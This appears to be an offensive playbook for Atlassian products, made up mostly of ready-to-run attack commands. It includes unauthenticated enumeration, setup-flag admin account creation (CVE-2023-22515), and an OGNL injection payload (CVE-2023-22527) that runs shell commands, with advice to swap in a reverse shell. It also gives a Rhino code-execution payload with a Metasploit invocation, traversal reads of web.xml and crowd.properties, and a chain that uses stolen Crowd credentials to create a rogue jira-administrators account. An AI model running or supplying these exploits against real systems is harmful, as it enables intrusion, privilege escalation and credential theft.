# Jira & Confluence Field Playbook

## Privilege Enumeration via `mypermissions`

**When to use:** Any Jira instance (Cloud or Data Center/Server) where you want to know what the current session — authenticated or anonymous — can actually do. Highest-value first check: confirm that an unauthenticated session holds `ADMINISTER`, `SYSTEM_ADMIN`, or project-admin rights.

**Preconditions:** None. `mypermissions` is reachable pre-auth on most deployments; from 1 Feb 2019 the endpoint requires a `permission` parameter (older builds answer without it).

**Actions:**

1. Query the unauthenticated session. Any `true` value is a privilege exposure; `ADMINISTER`/`SYSTEM_ADMIN`/`ADMINISTER_PROJECTS` is critical.
2. Repeat with a low-privilege authenticated session to catch unexpected grants.
3. Batch-request the full permission list in one call to reduce request volume.

```bash
# Check non-authenticated privileges
curl https://jira.some.example.com/rest/api/2/mypermissions | jq | grep -iB6 '"havePermission": true'
```

```bash
# Targeted permission probe
curl -s 'https://jira.example/rest/api/2/mypermissions?permissions=BROWSE_PROJECTS,CREATE_ISSUES,ADMINISTER_PROJECTS' | jq
```

```bash
# Bulk check of the full permission set, single request
PERMS=$(curl -s https://jira.example/rest/api/2/mypermissions | jq -r 'keys|join(",")')
curl -s "https://jira.example/rest/api/2/mypermissions?permissions=$PERMS" | jq '.permissions'
```

4. Probe both API versions; `/rest/api/3/mypermissions` mirrors `/rest/api/2/mypermissions`.

**Full permission vocabulary to query:** `ADD_COMMENTS`, `ADMINISTER`, `ADMINISTER_PROJECTS`, `ASSIGNABLE_USER`, `ASSIGN_ISSUES`, `BROWSE_PROJECTS`, `BULK_CHANGE`, `CLOSE_ISSUES`, `CREATE_ATTACHMENTS`, `CREATE_ISSUES`, `CREATE_PROJECT`, `CREATE_SHARED_OBJECTS`, `DELETE_ALL_ATTACHMENTS`, `DELETE_ALL_COMMENTS`, `DELETE_ALL_WORKLOGS`, `DELETE_ISSUES`, `DELETE_OWN_ATTACHMENTS`, `DELETE_OWN_COMMENTS`, `DELETE_OWN_WORKLOGS`, `EDIT_ALL_COMMENTS`, `EDIT_ALL_WORKLOGS`, `EDIT_ISSUES`, `EDIT_OWN_COMMENTS`, `EDIT_OWN_WORKLOGS`, `LINK_ISSUES`, `MANAGE_GROUP_FILTER_SUBSCRIPTIONS`, `MANAGE_SPRINTS_PERMISSION`, `MANAGE_WATCHERS`, `MODIFY_REPORTER`, `MOVE_ISSUES`, `RESOLVE_ISSUES`, `SCHEDULE_ISSUES`, `SET_ISSUE_SECURITY`, `SYSTEM_ADMIN`, `TRANSITION_ISSUES`, `USER_PICKER`, `VIEW_AGGREGATED_DATA`, `VIEW_DEV_TOOLS`, `VIEW_READONLY_WORKFLOW`, `VIEW_VOTERS_AND_WATCHERS`, `WORK_ON_ISSUES`.

## Unauthenticated Version & User Enumeration

**When to use:** Building a target profile before attempting exploits, or as a fast check for known-vulnerable Jira Server/Data Center builds.

**Actions:**

1. Pull server info. Anonymous access depends on deployment configuration — verify the response actually contains `version` before trusting the build number.
2. Test the user picker for anonymous username enumeration (broken authz check on older Jira Server builds — CVE-2019-3403). A JSON body with `users`, `total`, `header` and a non-zero `total` confirms enumeration is possible.
3. Test the hover endpoint for unauthenticated user enumeration (CVE-2020-14181). Presence of `user-hover-details` in the body confirms reachability.
4. Enumerate usernames, then feed them to the permission checks above.

```bash
curl -s https://jira.example/rest/api/2/serverInfo | jq '{version,buildNumber,serverTitle}'
curl -s 'https://jira.example/rest/api/2/user/picker?query=a' | jq '.total, .users[].name'
curl -s 'https://jira.example/secure/ViewUserHover.jspa?username=admin' | grep -c user-hover-details
```

5. Confirm a hover hit is real rather than a generic page by comparing a candidate name against a random nonexistent name.

```bash
curl -s 'https://jira.example/secure/ViewUserHover.jspa?username=admin' > /tmp/known.txt
curl -s 'https://jira.example/secure/ViewUserHover.jspa?username=zzq7xnotreal' > /tmp/random.txt
diff /tmp/known.txt /tmp/random.txt
```

## Confluence Setup Reactivation — Admin Account Creation (CVE-2023-22515)

**When to use:** Confluence Data Center/Server 8.0.0–8.5.1, publicly reachable, when you need an admin foothold.

**Actions:**

1. Confirm reachability of the server-info endpoint without authentication.
2. Read the build number and confirm it falls in 8.0.0–8.5.1.
3. Flip the `setupComplete` flag by posting `buildNumber` parameters to `/server-info.action`.
4. Re-run the setup wizard endpoint to create an administrator account.
5. Authenticate with the new credentials and re-verify privileges via `mypermissions`.

```bash
# 1. Reachability + build number
curl -s https://confluence.example/server-info.action

# 2. Toggle the setup flag
curl -s -X POST 'https://confluence.example/server-info.action' \
  -d 'buildNumber=8501' -d 'setupComplete=false'

# 3. Create an administrator
curl -s -X POST 'https://confluence.example/setup/setupadministrator.action' \
  --data-urlencode 'fullName=Operator' \
  --data-urlencode 'email=operator@example.com' \
  --data-urlencode 'username=operator' \
  --data-urlencode 'password=Sup3rS3cret!' \
  --data-urlencode 'confirm=Sup3rS3cret!'
```

## Confluence OGNL Template Injection (CVE-2023-22527)

**When to use:** Unauthenticated command execution on Confluence Data Center/Server 8.0.x–8.5.3 and 8.4.5 — specifically the vulnerable `text-inline.vm` Velocity template.

**Preconditions:** Target in the affected version range; `text-inline.vm` reachable at `/template/aui/text-inline.vm`; the request runs as the `confluence` OS user.

**Actions:**

1. Send the probe payload. The `x-cmd` response header carries the command output — that header is your confirmation of execution.
2. Replace `id` with the payload you actually want (reverse shell, credential dump, etc.).
3. Automate detection with the nuclei template (requires nuclei-templates ≥9.7.5).

```bash
curl -k -X POST "https://confluence.target.com/template/aui/text-inline.vm" \
-H 'Content-Type: application/x-www-form-urlencoded' \
--data 'label=aaa%27%2b#request.get("KEY_velocity.struts2.context").internalGet("ognl").findValue(#parameters.poc[0],{})%2b%27&poc=@org.apache.struts2.ServletActionContext@getResponse().setHeader("x-cmd",(new+freemarker.template.utility.Execute()).exec({"id"}))'
```

```bash
nuclei -t http/cves/2023/CVE-2023-22527.yaml -u https://confluence.target.com
```

## Confluence Code Macro Upload RCE (CVE-2024-21683)

**When to use:** You hold Confluence administrator access (or admin via CVE-2023-22515) and need code execution on a version whose Code Macro passes tainted content to the Rhino script engine.

**Preconditions:** Confluence administrator session.

**Actions:**

1. Create a `.lang` language definition file containing the payload.
2. In Confluence: Configure → Code Macro → add/upload the language definition.
3. Insert a Code Macro in any page and select the uploaded language — that triggers evaluation.
4. Automate the whole chain (auth → upload → execute) with the Metasploit module.

```
${"".getClass().forName("java.lang.Runtime").getRuntime().exec("id")}
```

```bash
msfconsole -q -x 'use exploit/multi/http/atlassian_confluence_rce_cve_2024_21683; set RHOSTS confluence.target.com; set RPORT 443; set SSL true; run'
```

## Atlassian Web-Resource Traversal

**When to use:** Any Atlassian Data Center application where you need to read in-context files (`WEB-INF/web.xml`, `WEB-INF/classes/crowd.properties`) without authentication.

**Mechanism:** The web-resource router treats `::` as an escaped slash. `Router.unescapeSlashes()` converts `::` back to `/` before the path reaches `ResourceServingHelpers.getResourceRelativeToWebResource()` → `createResourceWithRelativePath()`. A resource whose declared location ends in `/` supplies the base path; `..::` components in the resource name walk up from it.

**Scope limits (state these in reporting):** unauthenticated file read of *known* filenames only — it cannot list directories, discover unknown filenames, or escape the Tomcat application context to reach arbitrary host files.

**Actions:**

1. Pick the product-specific resource key and prefix from the table below. The key and prefix differ per product.
2. Send the request with `--path-as-is` so the traversal segments are preserved in the HTTP path.
3. Confirm success by the presence of the expected XML markers, not merely by HTTP 200.
4. Pivot from any credentials found (see Crowd chain below).

| Product | Request path |
|---|---|
| Jira | `/download/resources/jira.webresources:color-picker-popup/images/..::..::..::..::..::WEB-INF::web.xml` |
| Confluence | `/s/1/_/download/resources/com.atlassian.confluence.plugins.dashboard-actions/images/..::..::..::..::..::..::..::..::WEB-INF::web.xml` |
| Bitbucket | `/s/1.0/_/download/resources/com.atlassian.bitbucket.server.bitbucket-webpack-INTERNAL:avatar/avatar/..::..::..::..::..::WEB-INF::urlrewrite.xml` |

```bash
curl --path-as-is 'https://jira.example/download/resources/jira.webresources:color-picker-popup/images/..::..::..::..::..::WEB-INF::web.xml'
curl --path-as-is 'https://confluence.example/s/1/_/download/resources/com.atlassian.confluence.plugins.dashboard-actions/images/..::..::..::..::..::..::..::..::WEB-INF::web.xml'
curl --path-as-is 'https://bitbucket.example/s/1.0/_/download/resources/com.atlassian.bitbucket.server.bitbucket-webpack-INTERNAL:avatar/avatar/..::..::..::..::..::WEB-INF::urlrewrite.xml'
```

**Note on Bitbucket:** the working example targets `urlrewrite.xml` rather than `web.xml`, because `web.xml` was blocked on that deployment.

### Crowd Credential Pivot

**When to use:** Jira is integrated with Crowd and the traversal read succeeded.

**Actions:**

1. Read `WEB-INF/classes/crowd.properties` using the Jira traversal path (the `crowd.properties` target sits under the same `jira.webresources:color-picker-popup` base).
2. Extract `application.name`, the plaintext `application.password`, and the Crowd service URL.
3. Create an account in Crowd's user-management REST API.
4. Add the new account to `jira-administrators` via the direct group-membership endpoint.
5. Authenticate to Jira with the new account.

**Precondition:** The Crowd service must be reachable from your source IP. Crowd IP allowlisting blocks this pivot — if the file read works but Crowd calls fail, that is the allowlist, not a failed exploit.

```bash
curl -s --path-as-is 'https://jira.example/download/resources/jira.webresources:color-picker-popup/images/..::..::..::..::..::WEB-INF::classes::crowd.properties'

curl -s -X POST 'https://crowd.example/crowd/rest/usermanagement/1/user' \
  -u 'appname:apppassword' \
  -H 'Content-Type: application/json' \
  -d '{"name":"operator","emailAddress":"operator@example.com","password":"Sup3rS3cret!","displayName":"operator"}'

curl -s -X POST 'https://crowd.example/crowd/rest/usermanagement/1/group/user/direct?groupname=jira-administrators' \
  -u 'appname:apppassword' \
  -H 'Content-Type: application/json' \
  -d '{"name":"operator"}'
```

**Reporting caveat:** neither the file read nor the Crowd chain yields OS-level code execution.

### Jira-Only Legacy Variant (CVE-2021-26086)

**When to use:** Older Jira Server/Data Center where the resource-key path is not required.

**Mechanism:** A `;` path parameter after the `/s/<random>/_/` static prefix allows anonymous read of specific files. Atlassian tracking: JRASERVER-72695.

**Actions:**

1. Send the request with an arbitrary random segment and the `;` prefix.
2. Confirm the target is affected by the presence of `<web-app` and `</web-app>` in the body — a 200 alone is not proof.

```bash
curl --path-as-is 'https://jira.example/s/abc123/_/;/WEB-INF/web.xml'
```

### Multi-Product Validation Script

**When to use:** You want a single script to confirm the traversal against Jira, Confluence, and Bitbucket in one run.

**Actions:**

1. Save the script as `watchTowr-vs-Atlassian-CVE-2026-21589.py`.
2. Run it with the target base URL.
3. The script disables TLS certificate verification — always verify the raw HTTP response and the deployment context yourself before reporting a result.

```bash
python3 watchTowr-vs-Atlassian-CVE-2026-21589.py -H https://jira.example/
```

## Automated Enumeration

**When to use:** You need broad coverage of Jira instances (projects, issues, users, versions) faster than manual REST calls.

**Actions:**

1. Pick a tool: `Jiraffe` (comprehensive endpoint enumeration) or `jira_scan` (mass scanning).
2. Run against the target list, tuning for anonymous access where applicable.

```bash
git clone https://github.com/0x48piraj/Jiraffe && cd Jiraffe
python3 Jiraffe.py -u https://jira.example -o results.json
```

```bash
git clone https://github.com/bcoles/jira_scan && cd jira_scan
python3 jira_scan.py --url https://jira.example
```

## Service Desk Customer Portal Exposure

**When to use:** You need the external-facing customer portal entry point, or want to check whether the service desk front end leaks account data.

**Actions:**

1. Request the customer login page and note the portal branding/tenant.
2. Enumerate the tenant subdomain: `https://<companyname>.atlassian.net/servicedesk/customer/user/login`.

```bash
curl -s -o /dev/null -w '%{http_code} %{url_effective}\n' 'https://yourcompanyname.atlassian.net/servicedesk/customer/user/login'
```

## Plugin Module Reconnaissance

**When to use:** You want to enumerate the attack surface exposed by installed Atlassian plugins, or build your own plugin for testing.

**Actions:**

1. Enumerate plugin types present in the deployment:

| Module type | What it exposes |
|---|---|
| REST Plugin Module | RESTful API endpoints |
| Servlet Plugin Module | Java servlets deployed as part of a plugin |
| Macro Plugin Module | Confluence macros — parameterised HTML templates |

2. Locate the plugin inventory on the target (e.g. admin plugin manager) and note which servlet and REST paths each plugin exposes.
3. Test each discovered endpoint for unauthenticated access using the same anonymous/`mypermissions` technique.
